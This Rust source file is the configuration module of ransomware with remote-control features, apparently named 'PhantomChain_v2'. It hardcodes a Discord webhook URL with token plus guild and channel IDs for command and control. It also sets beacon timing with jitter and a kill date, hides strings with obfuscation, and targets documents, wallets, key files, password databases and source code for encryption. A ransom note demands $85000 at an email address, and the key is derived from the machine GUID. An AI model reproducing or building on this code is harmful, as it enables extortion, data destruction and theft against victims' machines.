use sha2::{Sha256, Digest};

pub struct Config {
    pub discord_bot_token: String,
    pub discord_guild_id: u64,
    pub discord_channel_id: u64,
    pub discord_webhook: String,
    pub encryption_key: [u8; 32],
    pub beacon_interval_ms: u64,
    pub jitter_percent: u8,
    pub kill_date: u64,
    pub target_extensions: Vec<String>,
    pub ransom_note: String,
}

impl Config {
    pub fn load() -> Self {
        // Token priority: environment variable > hardcoded
        // Set PC_TOKEN env var to override without recompiling
        let token = std::env::var("PC_TOKEN").unwrap_or_else(|_| {
            obfstr::obfstr!("YOUR_NEW_TOKEN_HERE").to_string()
        });

        let webhook = std::env::var("PC_WEBHOOK").unwrap_or_else(|_| {
            obfstr::obfstr!(
                "https://discord.com/api/webhooks/1520918673676697650/5bs7UCeyufQZmlF8RZTLONBBUm26CHUIk6B0tNSbcun_lTIkY36XiksR-DmBYnbWK7T5"
            ).to_string()
        });

        let channel_id: u64 = std::env::var("PC_CHANNEL")
            .ok()
            .and_then(|s| s.parse().ok())
            .unwrap_or(1520914737305751806);

        Config {
            discord_bot_token: token,
            discord_guild_id: 1520914737305751803,
            discord_channel_id: channel_id,
            discord_webhook: webhook,
            encryption_key: Self::derive_key(),
            beacon_interval_ms: 15_000,
            jitter_percent: 30,
            kill_date: 1788220800,
            target_extensions: vec![
                ".doc",".docx",".xls",".xlsx",".ppt",".pptx",".pdf",".txt",
                ".csv",".jpg",".png",".sql",".mdb",".wallet",".key",".pem",
                ".kdbx",".rdp",".ovpn",".py",".cs",".java",".sln",
            ].into_iter().map(String::from).collect(),
            ransom_note: obfstr::obfstr!(
                "YOUR FILES HAVE BEEN ENCRYPTED..PAY $85000\nContact: tp87er@gmail.com\n"
            ).to_string(),
        }
    }

    fn derive_key() -> [u8; 32] {
        let guid = crate::utils::win32::get_machine_guid();
        let mut h = Sha256::new();
        h.update(guid.as_bytes());
        h.update(b"PhantomChain_v2");
        let r = h.finalize();
        let mut k = [0u8; 32];
        k.copy_from_slice(&r);
        k
    }
}
